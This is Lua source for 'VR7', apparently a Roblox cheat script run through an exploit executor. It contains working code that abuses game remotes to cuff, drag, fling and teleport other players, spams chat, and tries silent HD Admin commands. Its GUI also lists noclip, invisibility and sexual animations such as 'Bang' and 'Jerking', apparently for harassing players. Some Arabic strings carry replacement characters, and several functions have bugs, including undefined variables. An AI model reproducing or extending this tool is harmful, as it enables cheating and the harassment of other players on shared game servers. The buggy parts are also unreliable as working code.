
if not game:IsLoaded() then
    game.Loaded:Wait()
end
if game.CoreGui:FindFirstChild("VR7") then
    game:GetService("StarterGui"):SetCore("SendNotification", {
        Title = "System VR7",
        Text = "\239\191\189\217\133 \216\170\217\129\216\185\217\138\217\132 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \217\133\216\179\216\168\217\130\216\167\216\140 \216\167\216\185\216\175 \216\167\217\132\216\175\216\174\217\136\217\132 \217\132\216\170\216\180\216\186\217\138\217\132\217\135 \217\133\216\172\216\175\216\175\216\167",
        Duration = 5
    })
else
    local VersionNumber = "10"
    _G.AntiFlingToggled = false
    local GetColorPalette = (function()
        local ColorPalette = {
            {
                r = 0,
                g = 0,
                b = 255,
                SecondaryRed = 0,
                SecondaryGreen = 0,
                SecondaryBlue = 140
            },
            {
                r = 255,
                g = 0,
                b = 0,
                SecondaryRed = 140,
                SecondaryGreen = 0,
                SecondaryBlue = 0
            },
            {
                r = 255,
                g = 215,
                b = 0,
                SecondaryRed = 180,
                SecondaryGreen = 120,
                SecondaryBlue = 0
            },
            {
                r = 255,
                g = 255,
                b = 255,
                SecondaryRed = 150,
                SecondaryGreen = 150,
                SecondaryBlue = 150
            },
            {
                r = 255,
                g = 15,
                b = 235,
                SecondaryRed = 106,
                SecondaryGreen = 2,
                SecondaryBlue = 106
            },
            {
                r = 127,
                g = 255,
                b = 189,
                SecondaryRed = 53,
                SecondaryGreen = 106,
                SecondaryBlue = 79
            },
            {
                r = 255,
                g = 170,
                b = 127,
                SecondaryRed = 90,
                SecondaryGreen = 60,
                SecondaryBlue = 45
            }
        }
        return ColorPalette[math.random(1, #ColorPalette)]
    end)()
    local PrimaryColorR = GetColorPalette.r
    local GreenComponent = GetColorPalette.g
    local BlueComponent = GetColorPalette.b
    local SecondaryRed = GetColorPalette.SecondaryRed
    local SecondaryGreen = GetColorPalette.SecondaryGreen
    local SecondaryBlue = GetColorPalette.SecondaryBlue
    local PlayersService = game:GetService("Players")
    local LocalPlayer = PlayersService.LocalPlayer
    game:GetService("TweenService")
    game:GetService("RunService")
    local LightingService = game:GetService("Lighting")
    local HttpService = game:GetService("HttpService")
    if not (syn and syn.request or (http and http.request or (http_request or fluxus and fluxus.request))) then
        local _ = request
    end
    local PlayerMouse = LocalPlayer:GetMouse()
    local TargetPlayerName = nil
    local SpeedMultiplier = 50
    local SavedPosition = nil
    local ToggleState = false
    local TrackedInstances = {}
    local CurrentCamera = workspace.CurrentCamera
    local NotificationText = "VR7 ON TOP"
    local FiresignalAvailable = pcall(function()
        assert(Firesignal)
    end)
    getgenv().Cuff = {
        Bring = false,
        Throw = false
    }
    workspace.FallenPartsDestroyHeight = - 500
    function GetCuff()
        local CuffInBackpack = Game.Players.LocalPlayer.Backpack:FindFirstChild("Cuffing", true)
        local CuffInCharacter = Game.Players.LocalPlayer.Character:FindFirstChild("Cuffing", true)
        return CuffInBackpack and CuffInBackpack.Parent or (CuffInCharacter and CuffInCharacter.Parent or false)
    end
    function SendNotify(NotificationTitle, NotificationText, NotificationDuration)
        Game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = NotificationTitle,
            Text = NotificationText,
            Duration = NotificationDuration
        })
        local NotificationSound = Instance.new("Sound", Game.Workspace)
        NotificationSound.SoundId = "rbxassetid://3398620867"
        NotificationSound.Volume = 10
        NotificationSound.Ended:Connect(function()
            NotificationSound:Destroy()
        end)
        local SoundInstance = NotificationSound
        NotificationSound.Play(SoundInstance)
    end
    function GetBomb(TargetPlayer)
        local CharacterItemsIterator, CharacterChildIterator, CharacterChildIndex = ipairs(TargetPlayer.Character:GetChildren())
        while true do
            local CharacterChild
            CharacterChildIndex, CharacterChild = CharacterItemsIterator(CharacterChildIterator, CharacterChildIndex)
            if CharacterChildIndex == nil then
                break
            end
            if CharacterChild:IsA("Tool") and CharacterChild.Name == "Bomb" then
                return CharacterChild
            end
        end
        local BackpackChildIterator, BackpackChildIteratorState, BackpackChildIndex = ipairs(TargetPlayer.Backpack:GetChildren())
        while true do
            local BombTool
            BackpackChildIndex, BombTool = BackpackChildIterator(BackpackChildIteratorState, BackpackChildIndex)
            if BackpackChildIndex == nil then
                break
            end
            if BombTool:IsA("Tool") and BombTool.Name == "Bomb" then
                return BombTool
            end
        end
        return nil
    end
    function GetDistanceFar(TargetPart)
        return (Game.Players.LocalPlayer.Character.HumanoidRootPart.Position - TargetPart.Position).Magnitude
    end
    function GetNearPlayers(ReferencePlayer, MaxDistance)
        local PlayersService = Game:GetService("Players")
        local NearbyPlayers = {}
        local PlayerCharacter = ReferencePlayer.Character
        if not PlayerCharacter then
            return NearbyPlayers
        end
        local HumanoidRootPart = PlayerCharacter:FindFirstChild("HumanoidRootPart")
        if not HumanoidRootPart then
            return NearbyPlayers
        end
        local PlayerIterator, PlayersList, Index = ipairs(PlayersService:GetPlayers())
        while true do
            local OtherPlayer
            Index, OtherPlayer = PlayerIterator(PlayersList, Index)
            if Index == nil then
                break
            end
            if OtherPlayer ~= ReferencePlayer then
                local PlayerCharacter = OtherPlayer.Character
                if PlayerCharacter then
                    local HumanoidRootPart = PlayerCharacter:FindFirstChild("HumanoidRootPart")
                    if HumanoidRootPart then
                        local DistanceToPlayer = (HumanoidRootPart.Position - HumanoidRootPart.Position).Magnitude
                        if DistanceToPlayer <= MaxDistance then
                            table.insert(NearbyPlayers, {
                                Player = OtherPlayer,
                                Distance = DistanceToPlayer
                            })
                        end
                    end
                end
            end
        end
        table.sort(NearbyPlayers, function(FirstPlayerEntry, SecondPlayerEntry)
            return FirstPlayerEntry.Distance < SecondPlayerEntry.Distance
        end)
        local PlayerIterator, PlayerIndex, CurrentPlayer = ipairs(NearbyPlayers)
        local NearPlayersList = {}
        while true do
            local PlayerInstance
            CurrentPlayer, PlayerInstance = PlayerIterator(PlayerIndex, CurrentPlayer)
            if CurrentPlayer == nil then
                break
            end
            table.insert(NearPlayersList, PlayerInstance.Player)
        end
        return NearPlayersList
    end
    function Send(MessageToSend)
        IsLegacyChat = Game:GetService("TextChatService").ChatVersion == Enum.ChatVersion.LegacyChatService
        if IsLegacyChat then
            Game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(tostring(MessageToSend), "All")
        else
            Game:GetService("TextChatService").TextChannels.RBXGeneral:SendAsync(tostring(MessageToSend))
        end
    end
    function GetRank()
        if Game:GetService("StarterGui"):FindFirstChild("HDAdminInterface") and Game:GetService("StarterGui").HDAdminInterface.Enabled then
            local RankNameText = Game:GetService("Players").LocalPlayer.PlayerGui.HDAdminInterface.MainFrame.Pages.About.Info.M2RankName.Text
            if RankNameText:sub(1, 1) == "\'" and RankNameText:sub(- 1) == "\'" then
                return RankNameText:sub(2, - 2)
            end
        end
        return "Not Enabled"
    end
    function GetUserPic(UserId)
        return Game:HttpGet("https://thumbnails.roblox.com/v1/users/avatar?userIds=" .. UserId .. "&size=420x420&format=Png&isCircular=false"):match("\"imageUrl\"%s*:%s*\"([^\"]+)\"")
    end
    function CheckHWID()
        local IteratorFunction, HwidList, CurrentHwid = ipairs({
            "57D3220E-B408-47A3-95B4-4B8063EC7EAD",
            "d5856005-51ea-496b-8e03-74ee7f287942",
            "2f0d1097-a47b-426d-80d6-618c7b2015fd"
        })
        while true do
            local ClientId
            CurrentHwid, ClientId = IteratorFunction(HwidList, CurrentHwid)
            if CurrentHwid == nil then
                break
            end
            if Game:GetService("RbxAnalyticsService"):GetClientId() == ClientId then
                return {
                    Value = true,
                    ClientId = ClientId
                }
            end
        end
        return {
            Value = false,
            ClientId = nil
        }
    end
    function GetDevice()
        return table.find({
            Enum.Platform.IOS,
            Enum.Platform.Android
        }, Game:GetService("UserInputService"):GetPlatform()) and "Mobile" or "PC"
    end
    function Execute(CommandName)
        if GetRank() and GetRank() ~= "Not Enabled" then
            Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName)
            SendNotify("System VR7", "Executed " .. Command, 5)
        else
            SendNotify("System VR7", "\239\191\189\217\132\216\167\216\179\217\129 \216\167\217\132\217\133\216\167\216\168 \216\186\217\138\216\177 \217\133\216\175\216\185\217\136\217\133", 5)
        end
    end
    function RandomChar()
        local RandomChars = {}
        for CharIndex = 1, math.random(1, 5) do
            RandomChars[CharIndex] = string.char(math.random(32, 126))
        end
        return table.concat(RandomChars)
    end
    function GetSofa()
        local BackpackIterator, BackpackState, ToolIndex = ipairs(Game.Players.LocalPlayer.Backpack:GetChildren())
        while true do
            local ToolInstance
            ToolIndex, ToolInstance = BackpackIterator(BackpackState, ToolIndex)
            if ToolIndex == nil then
                break
            end
            if ToolInstance:IsA("Tool") and ToolInstance.Name == "Couch" then
                ToolInstance.Parent = Game.Players.LocalPlayer.Character
                return ToolInstance
            end
        end
        local CharacterIterator, CharacterChildren, CharacterIndex = ipairs(Game.Players.LocalPlayer.Character:GetChildren())
        while true do
            local CouchTool
            CharacterIndex, CouchTool = CharacterIterator(CharacterChildren, CharacterIndex)
            if CharacterIndex == nil then
                break
            end
            if CouchTool:IsA("Tool") and CouchTool.Name == "Couch" then
                return CouchTool
            end
        end
        return nil
    end
    function BrookBring(TargetPlayerName, ShouldTeleportToPlayer)
        local TargetPlayer = Game.Players[TargetPlayerName]
        local PlatformPart
        if Game.Workspace:FindFirstChild("Platform") then
            PlatformPart = Game.Workspace:FindFirstChild("Platform")
        else
            PlatformPart = Instance.new("Part", Workspace)
            PlatformPart.Name = "Platform"
            PlatformPart.Anchored = true
            PlatformPart.Size = Vector3.new(200, 1, 200)
            PlatformPart.CFrame = CFrame.new(0, - 500, 0)
            PlatformPart.CanCollide = true
            PlatformPart.Transparency = 1
        end
        local OriginalCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
        local LoopCounter = 0
        local SineWaveCounter = 0
        while true do
            task.wait()
            LoopCounter = LoopCounter + 1
            local SofaInstance = GetSofa()
            if not SofaInstance then
                SendNotify("System VR7", "\239\191\189\216\173\216\170\216\167\216\172 \217\131\217\134\216\168\216\169 \216\173\216\170\216\167 \216\170\217\130\216\175\216\177 \216\170\216\179\216\173\216\168", 5)
                break
            end
            local TargetSeat = nil
            if SofaInstance.Seat1.Occupant ~= nil then
                if SofaInstance.Seat1.Occupant and SofaInstance.Seat1.Occupant == TargetPlayer.Character.Humanoid then
                    TargetSeat = SofaInstance.Seat1
                elseif SofaInstance.Seat1.Occupant and SofaInstance.Seat1.Occupant ~= TargetPlayer.Character.Humanoid then
                    if SofaInstance.Seat2.Occupant ~= nil then
                        if SofaInstance.Seat2.Occupant and SofaInstance.Seat2.Occupant == TargetPlayer.Character.Humanoid then
                            TargetSeat = SofaInstance.Seat2
                        end
                    else
                        TargetSeat = SofaInstance.Seat2
                    end
                end
            else
                TargetSeat = SofaInstance.Seat1
            end
            if TargetPlayer.Character.Humanoid.Sit and TargetPlayer.Character.Humanoid.SeatPart == TargetSeat then
                if ShouldTeleportToPlayer then
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OriginalCFrame
                    Game.Players.LocalPlayer.Character.Humanoid:ChangeState("GettingUp")
                else
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = PlatformPart.CFrame * CFrame.new(0, 5, 0)
                end
                wait(1)
                SofaInstance.Parent = Game.Players.LocalPlayer.Backpack
                break
            end
            if TargetPlayer.Character.Humanoid.Sit and TargetPlayer.Character.Humanoid.SeatPart ~= TargetSeat then
                SendNotify("System VR7", "\239\191\189\216\167\217\138\217\133\217\131\217\134 \216\179\216\173\216\168 \216\167\217\132\216\182\216\173\217\138\216\169 \217\132\216\167\217\134\217\135 \217\130\216\167\216\185\216\175", 5)
                break
            end
            if SofaInstance.Parent ~= Game.Players.LocalPlayer.Character then
                SofaInstance.Parent = Game.Players.LocalPlayer.Character
            end
            local SineOffset = math.sin(SineWaveCounter) * 4
            SineWaveCounter = SineWaveCounter + 0.2
            local TargetPosition = TargetPlayer.Character.HumanoidRootPart.Position + Vector3.new(0, - 4.5 + SineOffset, 0) + TargetPlayer.Character.HumanoidRootPart.CFrame.LookVector * - 0.7 + TargetPlayer.Character.HumanoidRootPart.Velocity * Vector3.new(0.2, 0, 0.2)
            local LookDirectionUnit = (TargetPlayer.Character.HumanoidRootPart.CFrame.LookVector * Vector3.new(1, 0, 1)).Unit
            TargetSeat.CFrame = CFrame.new(TargetPosition, TargetPosition - LookDirectionUnit)
            if LoopCounter >= 200 then
                break
            end
        end
        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OriginalCFrame
        Game.Players.LocalPlayer.Character.Humanoid:ChangeState("GettingUp")
    end
    function ChangeToggleColor(ToggleButton)
        Led = ToggleButton.Ticket_Asset
        if Led.ImageColor3 ~= Color3.fromRGB(255, 0, 0) then
            Led.ImageColor3 = Color3.fromRGB(255, 0, 0)
        else
            Led.ImageColor3 = Color3.fromRGB(0, 255, 0)
        end
    end
    function GetPing()
        return Game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue() / 1000
    end
    local function FindPlayerByName(PlayerNameInput)
        if PlayerNameInput == "" then
            return nil
        end
        local TrimmedInput = PlayerNameInput:match("^%s*(.-)%s*$")
        local PlayerIterator, PlayerList, PlayerIndex = ipairs(Game.Players:GetPlayers())
        while true do
            local PlayerInstance
            PlayerIndex, PlayerInstance = PlayerIterator(PlayerList, PlayerIndex)
            if PlayerIndex == nil then
                break
            end
            if PlayerInstance ~= Game.Players.LocalPlayer then
                local PlayerNameLower = PlayerInstance.Name:lower():match("^%s*(.-)%s*$")
                local DisplayNameLower = PlayerInstance.DisplayName:lower():match("^%s*(.-)%s*$")
                if PlayerNameLower:sub(1, # TrimmedInput) == TrimmedInput:lower() or DisplayNameLower:sub(1, # TrimmedInput) == TrimmedInput:lower() then
                    return PlayerInstance
                end
            end
        end
        return nil
    end
    local function IsValidPlayerName(PlayerNameInput)
        if PlayerNameInput == "" then
            return nil
        else
            local CleanedPlayerName = PlayerNameInput:lower():match("^%s*(.-)%s*$")
            local LocalPlayer = Game.Players.LocalPlayer
            if LocalPlayer.Name:lower():sub(1, # CleanedPlayerName) == CleanedPlayerName or LocalPlayer.DisplayName:lower():sub(1, # CleanedPlayerName) == CleanedPlayerName then
                return LocalPlayer
            else
                return nil
            end
        end
    end
    function GetCharacter(PlayerInstance)
        if PlayerInstance.Character then
            return PlayerInstance.Character
        end
    end
    function GetRoot(Player)
        if GetCharacter(Player):FindFirstChild("HumanoidRootPart") then
            return GetCharacter(Player).HumanoidRootPart
        end
    end
    function TeleportTO(TargetX, TargetY, TargetZ, TargetPlayer, TeleportMode)
        pcall(function()
            if TeleportMode ~= "safe" then
                GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                if TargetPlayer ~= "pos" then
                    GetRoot(LocalPlayer).CFrame = CFrame.new(GetRoot(TargetPlayer).Position) + Vector3.new(0, 2, 0)
                else
                    GetRoot(LocalPlayer).CFrame = CFrame.new(TargetX, TargetY, TargetZ)
                end
            else
                task.spawn(function()
                    for _ = 1, 30 do
                        task.wait()
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                        if TargetPlayer ~= "pos" then
                            GetRoot(LocalPlayer).CFrame = CFrame.new(GetRoot(TargetPlayer).Position) + Vector3.new(0, 2, 0)
                        else
                            GetRoot(LocalPlayer).CFrame = CFrame.new(TargetX, TargetY, TargetZ)
                        end
                    end
                end)
            end
        end)
    end
    local function IsRootPartValid()
        if RootPart then
            local NextPlayerIterator = next
            local PlayersList, CurrentPlayer = PlayersService:GetPlayers()
            while true do
                local PlayerInstance
                CurrentPlayer, PlayerInstance = NextPlayerIterator(PlayersList, CurrentPlayer)
                if CurrentPlayer == nil then
                    break
                end
                if PlayerInstance ~= LocalPlayer then
                    local CharacterOrHumanoid = PlayerInstance.Character
                    if CharacterOrHumanoid then
                        CharacterOrHumanoid = CharacterOrHumanoid:FindFirstChildWhichIsA("Humanoid")
                    end
                    local RootPartOrCharacter
                    if CharacterOrHumanoid then
                        RootPartOrCharacter = CharacterOrHumanoid.RootPart
                    else
                        RootPartOrCharacter = CharacterOrHumanoid
                    end
                    if RootPartOrCharacter and (RootPart.Position - RootPartOrCharacter.Position).Magnitude < 2 then
                        local NextFunction = next
                        local AnimationTracksIterator, CurrentTrack = CharacterOrHumanoid:GetPlayingAnimationTracks()
                        while true do
                            local TrackValue
                            CurrentTrack, TrackValue = NextFunction(AnimationTracksIterator, CurrentTrack)
                            if CurrentTrack == nil then
                                break
                            end
                            if TrackValue.Animation and TrackValue.Animation.AnimationId:match("148840371") or TrackValue.Animation.AnimationId:match("5918726674") then
                                return true
                            end
                        end
                        return false
                    end
                end
            end
        end
        return false
    end
    function PredictionTP(TargetCharacter, TargetCharacter)
        local TargetRootPart = GetRoot(TargetCharacter)
        local TargetPosition = TargetRootPart.Position
        local TargetVelocity = TargetRootPart.Velocity
        GetRoot(LocalPlayer).CFrame = CFrame.new(TargetPosition.X + TargetVelocity.X * (GetPing() * 3.5), TargetPosition.Y + TargetVelocity.Y * (GetPing() * 2), TargetPosition.Z + TargetVelocity.Z * (GetPing() * 3.5))
        if TargetCharacter == "safe" then
            task.wait()
            GetRoot(LocalPlayer).CFrame = CFrame.new(TargetPosition)
            task.wait()
            GetRoot(LocalPlayer).CFrame = CFrame.new(TargetPosition.X + TargetVelocity.X * (GetPing() * 3.5), TargetPosition.Y + TargetVelocity.Y * (GetPing() * 2), TargetPosition.Z + TargetVelocity.Z * (GetPing() * 3.5))
        end
    end
    function Cuffbring()
        if getgenv().Cuff.Bring then
            local CuffedTool = GetCuff()
            if not CuffedTool then
                Game:GetService("StarterGui"):SetCore("SendNotification", {
                    Title = "System VR7",
                    Text = "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169",
                    Duration = 5
                })
                return
            end
            local PlayerDeathTimes = {}
            local PlayerConnections = {}
            local function HandlePlayerAdded(Player)
                local function TrackPlayerCharacter(Character)
                    local Humanoid = Character:FindFirstChildOfClass("Humanoid")
                    if Humanoid then
                        local DeathConnection = Humanoid.Died:Connect(function()
                            PlayerDeathTimes[Player] = Os.Time()
                        end)
                        table.insert(PlayerConnections, DeathConnection)
                    end
                end
                if Player.Character then
                    TrackPlayerCharacter(Player.Character)
                end
                local CharacterAddedConnection = Player.CharacterAdded:Connect(TrackPlayerCharacter)
                table.insert(PlayerConnections, CharacterAddedConnection)
            end
            local PlayerIterator, PlayerIndex, CurrentPlayer = ipairs(Game.Players:GetPlayers())
            local PlayerConnections = PlayerDeathTimes
            local ConnectionList = PlayerConnections
            while true do
                local PlayerOrNil
                CurrentPlayer, PlayerOrNil = PlayerIterator(PlayerIndex, CurrentPlayer)
                if CurrentPlayer == nil then
                    break
                end
                HandlePlayerAdded(PlayerOrNil)
            end
            local PlayerAddedConnection = Game.Players.PlayerAdded:Connect(HandlePlayerAdded)
            table.insert(ConnectionList, PlayerAddedConnection)
            task.spawn(function()
                if getgenv().Cuff.Throw then
                    local OriginalCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
                    while getgenv().Cuff.Throw do
                        wait()
                        pcall(function()
                            Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(0, 1000000, 0) * CFrame.Angles(math.rad(- 90), 0, 0)
                            Game.Players.LocalPlayer.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.new()
                            Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                        end)
                    end
                    pcall(function()
                        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OriginalCFrame
                        Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                    end)
                end
            end)
            while getgenv().Cuff.Bring do
                wait()
                local PlayerIterator, PlayerList, CurrentIndex = ipairs(Game.Players:GetPlayers())
                while true do
                    local TargetPlayer
                    CurrentIndex, TargetPlayer = PlayerIterator(PlayerList, CurrentIndex)
                    if CurrentIndex == nil or not getgenv().Cuff.Bring then
                        break
                    end
                    if TargetPlayer ~= Game.Players.LocalPlayer and TargetPlayer.Character and (not TargetPlayer.Character:FindFirstChild("ForceField") and (not PlayerConnections[TargetPlayer] or Os.Time() - PlayerConnections[TargetPlayer] > 8)) then
                        pcall(function()
                            if CuffedTool and CuffedTool.Parent == Game.Players.LocalPlayer.Backpack then
                                CuffedTool.Parent = Game.Players.LocalPlayer.Character
                            end
                            CuffedTool.RemoteEvent:FireServer(TargetPlayer.Character.HumanoidRootPart, "Cuff")
                            task.wait(0.3)
                        end)
                    end
                end
            end
            local IteratorFunction, PlayerList, Index = ipairs(ConnectionList)
            while true do
                local Connection
                Index, Connection = IteratorFunction(PlayerList, Index)
                if Index == nil then
                    break
                end
                if Connection and Connection.Connected then
                    Connection:Disconnect()
                end
            end
        end
    end
    function GetRandomCharacter()
        local RandomCharacters = {
            "a",
            "b",
            "c",
            "d",
            "e",
            "f",
            "g",
            "h",
            "i",
            "j",
            "k",
            "l",
            "m",
            "n",
            "o",
            "p",
            "q",
            "r",
            "s",
            "t",
            "u",
            "v",
            "w",
            "x",
            "y",
            "z",
            "1",
            "2",
            "3",
            "4",
            "5",
            "6",
            "7",
            "8",
            "9"
        }
        return RandomCharacters[math.random(1, # RandomCharacters)]
    end
    function WhatTime()
        return Os.Date("*t").Hour >= 12 and "dark" or "light"
    end
    function PlayAnim(AnimationId, TimePosition, PlaybackSpeed, DisableAnimate)
        local ShouldDisableAnimate = DisableAnimate
        pcall(function()
            if not ShouldDisableAnimate then
                LocalPlayer.Character.Animate.Disabled = false
            end
            local Humanoid = LocalPlayer.Character.Humanoid
            local PlayingAnimationTracks = Humanoid:GetPlayingAnimationTracks()
            local AnimationTrackIterator, AnimationTrackTable, AnimationTrackKey = pairs(PlayingAnimationTracks)
            while true do
                local CurrentAnimationTrack
                AnimationTrackKey, CurrentAnimationTrack = AnimationTrackIterator(AnimationTrackTable, AnimationTrackKey)
                if AnimationTrackKey == nil then
                    break
                end
                CurrentAnimationTrack:Stop()
            end
            LocalPlayer.Character.Animate.Disabled = true
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://" .. AnimationId
            local AnimationTrack = Humanoid:LoadAnimation(AnimationInstance)
            AnimationTrack:Play()
            AnimationTrack.TimePosition = TimePosition
            AnimationTrack:AdjustSpeed(PlaybackSpeed)
            AnimationTrack.Stopped:Connect(function()
                LocalPlayer.Character.Animate.Disabled = false
                local PairsIterator, AnimationTable, TrackName = pairs(PlayingAnimationTracks)
                while true do
                    local AnimationTrack
                    TrackName, AnimationTrack = PairsIterator(AnimationTable, TrackName)
                    if TrackName == nil then
                        break
                    end
                    AnimationTrack:Stop()
                end
                AnimationInstance:Destroy()
            end)
        end)
    end
    function StopAnim()
        Game.Players.LocalPlayer.Character.Animate.Disabled = false
        local PlayingTracks = Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks()
        local TrackIterator, TrackTable, AnimationTrack = pairs(PlayingTracks)
        while true do
            local CurrentAnimationTrack
            AnimationTrack, CurrentAnimationTrack = TrackIterator(TrackTable, AnimationTrack)
            if AnimationTrack == nil then
                break
            end
            CurrentAnimationTrack:Stop()
        end
        wait(0.1)
    end
    function CheckAnim(TargetAnimationId)
        local PlayingAnimationTracks = LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks()
        local AnimationTrackIterator, AnimationTrackState, AnimationTrack = pairs(PlayingAnimationTracks)
        while true do
            local AnimationTrackInfo
            AnimationTrack, AnimationTrackInfo = AnimationTrackIterator(AnimationTrackState, AnimationTrack)
            if AnimationTrack == nil then
                break
            end
            local AnimationIdNumber = AnimationTrackInfo.Animation.AnimationId:match("%d+")
            if tonumber(AnimationIdNumber) == tonumber(TargetAnimationId) then
                return true
            end
        end
        return false
    end
    local MainScreenGui = Instance.new("ScreenGui")
    local BackgroundImageLabel = Instance.new("ImageLabel")
    local BackgroundUIStroke = Instance.new("UIStroke")
    local TitleBarLabel = Instance.new("TextLabel")
    local SectionList = Instance.new("Frame")
    local HomeSectionButton = Instance.new("TextButton")
    local GameSectionButton = Instance.new("TextButton")
    local CharacterSectionButton = Instance.new("TextButton")
    local TargetSectionButton = Instance.new("TextButton")
    local AnimationsSectionButton = Instance.new("TextButton")
    local MiscSectionButton = Instance.new("TextButton")
    local CreditsSectionButton = Instance.new("TextButton")
    local GameSectionFrame = Instance.new("ScrollingFrame")
    local ChatMissingButton = Instance.new("TextButton")
    local JerkingButton = Instance.new("TextButton")
    Instance.new("TextButton")
    Instance.new("TextButton")
    local SpamButton = Instance.new("TextButton")
    local CommandInput = Instance.new("TextBox")
    local ChatBar = Instance.new("TextBox")
    local HomeSection = Instance.new("ScrollingFrame")
    local ProfileImage = Instance.new("ImageLabel")
    local UIStrokeInstance = Instance.new("UIStroke")
    local WelcomeLabel = Instance.new("TextLabel")
    local AlertLabel = Instance.new("TextLabel")
    local AnnounceLabelFrame = Instance.new("Frame")
    local AnnounceLabel = Instance.new("TextLabel")
    local CharacterSectionFrame = Instance.new("ScrollingFrame")
    local WalkSpeedButton = Instance.new("TextButton")
    local WalkSpeedInput = Instance.new("TextBox")
    local ClearCheckpointButton = Instance.new("TextButton")
    local JumpPowerInput = Instance.new("TextBox")
    local JumpPowerButton = Instance.new("TextButton")
    local SaveCheckpointButton = Instance.new("TextButton")
    local NoclipButton = Instance.new("TextButton")
    local InvisibleButton = Instance.new("TextButton")
    local RespawnButton = Instance.new("TextButton")
    local ShiftLockButton = Instance.new("TextButton")
    local TeleportToolButton = Instance.new("TextButton")
    local FlySpeedButton = Instance.new("TextButton")
    local FlySpeedInput = Instance.new("TextBox")
    local ToggleButton = Instance.new("TextButton")
    local TargetSectionFrame = Instance.new("ScrollingFrame")
    local TargetImage = Instance.new("ImageLabel")
    local ClickTargetToolButton = Instance.new("ImageButton")
    local TargetNameInput = Instance.new("TextBox")
    local UserIDTargetLabel = Instance.new("TextLabel")
    local ViewTargetButton = Instance.new("TextButton")
    local ViewTargetButton = Instance.new("TextButton")
    local FlingTargetButton = Instance.new("TextButton")
    local FocusTargetButton = Instance.new("TextButton")
    local TargetButton = Instance.new("TextButton")
    local RepeatTalkButton = Instance.new("TextButton")
    local TeleportTargetButton = Instance.new("TextButton")
    local HeadsitTargetButton = Instance.new("TextButton")
    local StandTargetButton = Instance.new("TextButton")
    local BackpackTargetButton = Instance.new("TextButton")
    local TargetButton = Instance.new("TextButton")
    local MovingSectionFrame = Instance.new("ScrollingFrame")
    local DancingSectionFrame = Instance.new("ScrollingFrame")
    local AnimationsSection = Instance.new("ScrollingFrame")
    local VampireAnimButton = Instance.new("TextButton")
    local DefaultAnimButton = Instance.new("TextButton")
    local HeroAnimButton = Instance.new("TextButton")
    local ZombieClassicAnimButton = Instance.new("TextButton")
    local MageAnimButton = Instance.new("TextButton")
    local GhostAnimButton = Instance.new("TextButton")
    local ElderAnimButton = Instance.new("TextButton")
    local LevitationAnimButton = Instance.new("TextButton")
    local AstronautAnimButton = Instance.new("TextButton")
    local NinjaAnimButton = Instance.new("TextButton")
    local WerewolfAnimButton = Instance.new("TextButton")
    local CartoonAnimButton = Instance.new("TextButton")
    local PirateAnimButton = Instance.new("TextButton")
    local SneakyAnimButton = Instance.new("TextButton")
    local ToyAnimButton = Instance.new("TextButton")
    local KnightAnimButton = Instance.new("TextButton")
    local StylizedAnimButton = Instance.new("TextButton")
    local StylishAnimButton = Instance.new("TextButton")
    local BubblyAnimButton = Instance.new("TextButton")
    local RobotAnimButton = Instance.new("TextButton")
    local ChoseAnimationButton1 = Instance.new("TextButton")
    local AnimationButton2 = Instance.new("TextButton")
    local ConfidentAnimButton = Instance.new("TextButton")
    local PopstarButton = Instance.new("TextButton")
    local PrincessButton = Instance.new("TextButton")
    local CowboyAnimButton = Instance.new("TextButton")
    local PatrolAnimButton = Instance.new("TextButton")
    local AnimationButton = Instance.new("TextButton")
    getgenv().SaluteAnimationR15 = Instance.new("TextButton")
    getgenv().DoggyAnimationButton = Instance.new("TextButton")
    getgenv().Sb3awyAnimationButton = Instance.new("TextButton")
    getgenv().ZombieWalkAnimationR15 = Instance.new("TextButton")
    getgenv().FlingArmsButton = Instance.new("TextButton")
    getgenv().DolphinAnimationButton = Instance.new("TextButton")
    getgenv().SleepyAnimationButton = Instance.new("TextButton")
    getgenv().HugButton = Instance.new("TextButton")
    getgenv().CrazyAnimationR15 = Instance.new("TextButton")
    getgenv().B3b3AnimationButtonR15 = Instance.new("TextButton")
    getgenv().ArmcutAnimationButtonR6 = Instance.new("TextButton")
    getgenv().BoxesAnimationR6 = Instance.new("TextButton")
    getgenv().FaintAnimationButton = Instance.new("TextButton")
    getgenv().BangAnimationButton = Instance.new("TextButton")
    getgenv().HugAnimationR6 = Instance.new("TextButton")
    getgenv().BackpackHeadAnimationR6 = Instance.new("TextButton")
    getgenv().FloatingHeadAnimationR6 = Instance.new("TextButton")
    getgenv().IllusionAnimationR6 = Instance.new("TextButton")
    getgenv().JerkingAnimationButton = Instance.new("TextButton")
    getgenv().InsaneAnimationButton = Instance.new("TextButton")
    local MiscSectionFrame = Instance.new("ScrollingFrame")
    local AntiFlingButton = Instance.new("TextButton")
    local AntiChatSpyButton = Instance.new("TextButton")
    local AntiAFKButton = Instance.new("TextButton")
    local ShadersButton = Instance.new("TextButton")
    local DayButton = Instance.new("TextButton")
    local NightButton = Instance.new("TextButton")
    local RejoinButton = Instance.new("TextButton")
    local InfYieldButton = Instance.new("TextButton")
    local ServerHopButton = Instance.new("TextButton")
    local AdButton = Instance.new("TextButton")
    local FreeEmotesButton = Instance.new("TextButton")
    local ChatBoxInput = Instance.new("TextBox")
